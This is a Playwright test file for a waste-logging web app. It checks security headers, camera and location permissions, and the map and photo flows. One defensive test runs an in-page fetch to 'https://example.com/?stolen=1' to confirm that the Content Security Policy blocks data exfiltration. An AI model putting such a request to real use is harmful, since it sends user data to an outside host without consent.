// F7: the headers are there, and camera, location, map and photos still work with them on.
import { expect, test } from '@playwright/test';
import { admin, agreeToTerms, CORNER, resident, stubMap, watchHeaders } from './browser';

test.use({ permissions: ['geolocation'], geolocation: CORNER, launchOptions: { args: ['--use-gl=swiftshader'] } });

test('every page and API answer carries the headers', async ({ request }) => {
  for (const url of ['/', '/r', '/admin', '/api/store', '/api/jobs', '/manifest.webmanifest']) {
    const h = (await request.get(url)).headers();
    expect(h['content-security-policy'], url).toContain("frame-ancestors 'none'");
    expect(h['permissions-policy'], url).toContain('camera=(self), geolocation=(self)');
    expect(h['x-content-type-options'], url).toBe('nosniff');
    expect(h['x-powered-by'], url).toBeUndefined();
  }
});

test('the scheduled route refuses a visitor', async ({ request }) => { expect((await request.get('/api/jobs')).status()).toBe(401); });

test('camera, location, map and photo preview still work', async ({ context, page }) => {
  await stubMap(context);
  const headers = await watchHeaders(context);
  const styles: string[] = [];
  page.on('response', (r) => { if (r.url().includes('openfreemap')) styles.push(r.url()); });
  await page.goto('/r');
  await agreeToTerms(page);
  await expect(page.getByRole('region', { name: 'Map of logged waste' }).locator('canvas').first()).toBeVisible();
  await expect.poll(() => styles.length).toBeGreaterThan(0);

  await resident.takePhoto(page, 'Log waste');
  await resident.placeFound(page); // real browser location, not the demo one
  // The test browser has no camera, so ask it what the page is allowed to use.
  expect(await page.evaluate(() => {
    const policy = (document as unknown as { featurePolicy: { allowsFeature(f: string): boolean } }).featurePolicy;
    return ['camera', 'geolocation', 'microphone'].map((f) => policy.allowsFeature(f));
  })).toEqual([true, true, false]);
  const preview = page.getByAltText('Preview of your photo');
  await expect(preview).toBeVisible();
  expect(await preview.evaluate((i: HTMLImageElement) => i.naturalWidth)).toBeGreaterThan(0);

  await resident.send(page);
  await resident.backToMap(page);
  await admin.open(page);
  await admin.press(page, 'Approve');
  await admin.tab(page, 'On the street').click();
  await expect(page.locator('main canvas').filter({ visible: true })).toBeVisible(); // the admin map
  headers.expectNothingBlocked();
});

test('the page cannot send data to an address the app does not use', async ({ page }) => {
  await page.goto('/');
  expect(await page.evaluate(() => fetch('https://example.com/?stolen=1', { mode: 'no-cors' }).then(() => 'sent', () => 'blocked'))).toBe('blocked');
});
